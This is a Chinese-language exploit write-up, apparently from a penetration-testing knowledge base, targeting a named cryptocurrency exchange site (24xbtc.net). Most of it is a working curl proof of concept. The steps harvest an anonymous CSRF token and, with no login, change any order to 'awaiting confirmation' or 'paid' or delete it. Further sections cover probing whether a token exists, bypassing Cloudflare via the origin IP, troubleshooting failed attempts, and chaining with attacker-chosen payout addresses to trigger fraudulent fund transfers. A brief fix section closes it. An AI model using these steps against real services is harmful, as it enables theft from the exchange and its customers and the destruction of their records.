# 24xbtc.net（Yii2 换汇所）订单状态机零鉴权篡改：pending 置「待确认」/ i-paid 置「已付款」/ remove 删除

## 一句话

`/exchanger/steps/pending`、`/exchanger/steps/i-paid`、`/exchanger/steps/remove` 三个写口同构：只用 URL 查询参数 `id` 里的订单 token 定位记录，**既不校验登录态，也不比对订单归属**（Yii2 控制器直接把 `$request->get('id')` 当主键查表写状态，`behaviors()` 未挂 `AccessControl`）。任何匿名会话先 GET 一次 `/obmen_<GIVE>_to_<RECEIVE>` 自取 `_csrf-site`，即可把任意订单按状态机一路推进：`Новая` → `Ожидает подтверждения` → `Оплачено`，或直接删除。订单页 `/order/<token>` 匿名可读（金额/币种/单号/收款地址）。

`Ожидает подтверждения` 是运营侧「待确认/待打款」档位（订单页文案「Оператор произведет выплату в течение 30 минут」），因此匿名推进即等于**凭空制造待打款工单**；同站 `save-bid` 又允许匿名建单且 `Bid[recipientAddress]` 客户端可控，两者串联即「自建订单（填自己的收款地址）→ 匿名置为待确认/已付款 → 运营按订单地址打款」的完整资金下发驱动链。

## 前置条件

- 零账号、零 Cookie、零 Token；目标 443 可达。
- 任意换汇对页面 `/obmen_<GIVE>_to_<RECEIVE>`（如 `/obmen_BTC_to_USDC`）可访问——这是 CSRF token 的匿名来源。
- 已知一个订单 token：`/order/<token>`，6–10 位 base64url 随机串（大小写字母/数字/`-`/`_`），**非顺序、不可数字枚举**；可自建单获得，或来自分享链接/客服转发/Referer/日志。
- 建议 `curl -sk --noproxy '*'` 直连；Cloudflare 前置时用 `--resolve <domain>:443:<origin_ip>` 固定源站，避免边缘质询/缓存干扰。串行 ≥1s，不做批量。

## 复现步骤

### 0) 基线（全新会话 A）

```bash
H='https://<exchange_host>'
curl -sk --noproxy '*' "$H/order/<order_token>" -o base.html
grep -o 'Статус заявки[^<]*' base.html        # 期望：Новая
```

### 1) 同一会话自取 CSRF（CSRF 只是形式门槛）

```bash
J=cj.txt
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
curl -sk --noproxy '*' -A "$UA" -c $J "$H/obmen_BTC_to_USDC" -o obmen.html
CSRF=$(grep -oE 'name="_csrf-site"[^>]*value="[^"]+"' obmen.html | head -1 | sed 's/.*value="//;s/"//')
# 也可直接用 Set-Cookie: _csrf-site=... 或 <meta name="csrf-token" content="...">
CACHE=$(grep -o 'name="Bid\[cache\]" value="[^"]*"' obmen.html | sed 's/.*value="//;s/"//')
```

### 2) 匿名把任意订单推进到「等待确认」（核心 PoC）

```bash
curl -sk --noproxy '*' -A "$UA" -b $J -c $J -D - -o /dev/null \
  -X POST "$H/exchanger/steps/pending?id=<order_token>" \
  --data-urlencode "_csrf-site=$CSRF"
# 期望：HTTP/1.1 302   Location: $H/order/<order_token>
```

> 只有 POST 生效：`GET /exchanger/steps/pending?id=<token>` 返回 302 但状态不变（页面链接为 `data-method="post"`）。

### 3) 用**全新无 Cookie 会话**验证落库

```bash
curl -sk --noproxy '*' "$H/order/<order_token>" -o after.html
grep -o 'Статус заявки[^<]*' after.html        # 期望：Ожидает подтверждения
```

此时页面已无 i-paid 按钮，仅剩 `/exchanger/steps/remove?id=...&action=delete` 链接 —— 证明确实进入了运营侧「待确认」队列语义。

### 4) 继续推进到「已付款」（新会话重新自取 CSRF）

```bash
J2=cj2.txt
curl -sk --noproxy '*' -A "$UA" -c $J2 "$H/obmen_BTC_to_USDC" -o o2.html
CSRF2=$(grep -oE 'name="_csrf-site"[^>]*value="[^"]+"' o2.html | head -1 | sed 's/.*value="//;s/"//')
curl -sk --noproxy '*' -A "$UA" -b $J2 -D - -o /dev/null \
  -X POST "$H/exchanger/steps/i-paid?id=<order_token>" \
  --data-urlencode "_csrf-site=$CSRF2"
# 期望 302 → 第三方全新会话 GET 订单页：Оплачено
```

### 5) 匿名删除任意订单

```bash
curl -sk --noproxy '*' -A "$UA" -b $J -c $J -D - -o /dev/null \
  -X POST "$H/exchanger/steps/remove?id=<order_token>&action=delete" \
  --data-urlencode "_csrf-site=$CSRF"
# 期望：302  Location: $H/
curl -sk --noproxy '*' -o /dev/null -w '%{http_code}\n' "$H/order/<order_token>"   # 期望 404
```

### 6) 订单 token 存在性 oracle

```bash
# 存在 token → 302 ；不存在 → 404（27058~27098B 统一 404 模板）
curl -sk --noproxy '*' -A "$UA" -b $J -o /dev/null -w '%{http_code}\n' \
  -X POST "$H/exchanger/steps/pending?id=1" --data-urlencode "_csrf-site=$CSRF"
# id=zzzzzzzzzz / id=（空） 同为 404
```

## 判据

1. 基线订单状态为未付款（Новая），记录页面字节数。
2. POST `pending` 返回 302 且 `Location` 指回同一订单页。
3. 用**全新无 Cookie 会话**读取该订单页，状态变为 `Ожидает подтверждения`（字节数一般下降，因为 i-paid 表单消失）⇒ 写入已落库、与操作者会话无关。
4. 继 POST `i-paid` 后第三方会话读到 `Оплачено` ⇒ 完整状态机匿名可驱动。
5. POST `remove?action=delete` → 302 到首页，随后订单页 404 ⇒ 删除落库。
6. 阴性/对照（证明不是回显而是真写库）：不带 `_csrf-site` 的 POST → **400** 且状态保持 Новая；`GET pending` → 302 但状态不变；不存在 token → 404。

## 影响

- **运营队列被任意改写**：`Ожидает подтверждения` 位于 `Новая` 与 `Оплачено` 之间，匿名可把他人订单凭空推进「待确认/待打款」，制造虚假工单；再配合同样免鉴权的 `i-paid` 推到 `Оплачено`，等于绕过全部身份与归属校验。
- **销毁凭证**：`remove` 匿名删除任意订单，交易痕迹消失。
- **资金下发驱动点**：订单页是运营处理资金下发的核心界面，收款地址来自匿名可控的 `Bid[recipientAddress]`。
- **token oracle**：pending/i-paid 对存在 token 302、不存在 404，构成稳定存在性判定面（但 token 每单随机、非顺序，不可枚举）。

定级：单条为 **high**（需先持有订单 token，前提是 token 泄露）；与 save-bid 收款地址可控串联后的资金链为 critical。

## 根本原因

Yii2 控制器动作 `pending` / `i-paid` / `remove` 直接把 `Yii::$app->request->get('id')` 当作订单主键做查表与状态写入，既未取 `Yii::$app->user->id` 做归属比对（订单表无 user 关联校验），也未走 RBAC / `behaviors()` 的 `AccessControl` 过滤器。CSRF（`_csrf-site`）虽开启，但 token 任何匿名访客都能从任意 `/obmen_*` 页面的 meta / hidden input / Set-Cookie 自取，因此只防跨站伪造、不构成访问控制。

## 失败时的常见原因

1. 没先 GET `/obmen_*` 取 `_csrf-site` → POST 400（Yii2 CSRF 拦截），容易被误读成「端点不可用」。
2. **只发了 GET** → 302 但状态不变，从而误判「无可利用状态迁移」。必须 POST（页面链接 `data-method="post"`）。
3. CSRF token 与 Cookie 不同会话 → 400/419；`-b`/`-c` 必须成对。
4. 订单 token 大小写敏感、必须原样；截断/URL 编码错误 → 404。
5. 走平台 mitm 代理或 Cloudflare 边缘质询 → 响应被改写/TLS EOF 造成假阴性；用 `--noproxy '*'`，必要时 `--resolve` 直连源站。
6. 删除接口参数名为 `action=delete`；只 POST 不带 action 可能不触发。

## 否定结论（省时）

- 订单 token 非自增数字主键：数字 id（1631490/1/11）、单引号、`OR 1=1`、`AND 1=1` vs `AND 1=2` 全部 404，响应体统一 Yii2 404 模板、无字节差异、无 500/SQL 报错 ⇒ 按 token 精确查表，无 SQL 注入面，不要在这条线上继续打。
- 无速率限制：1 秒内多次 POST 均 302；但 token 空间大不可枚举，必须先取得合法 token。
- `pending` 在缺 `id` 时返回 400 —— **不能用这个 400 判定「接口无写能力」**，带上合法 token + 自取 CSRF 即真实改库（本条目即是对前一轮误判的证伪）。

## 修复建议

三个写口统一加登录 + 订单归属校验（订单 token 与会话绑定），服务端状态机限制合法迁移方向与前置条件，操作加一次性签名 token，并补限速与审计日志。

## 关联

- 同站 save-bid 最小额绕过：kb#28260；注册即登录 + /order/{token} 匿名读单：kb#28277；Cloudflare 源站直连：kb#28247；源站 22/3306 暴露：kb#28248。
- 检索词：24xbtc、Yii2、exchanger/steps、pending、i-paid、remove、订单状态机、Ожидает подтверждения、Оплачено、BOLA、CSRF、存在性 oracle、обменник、资金下发。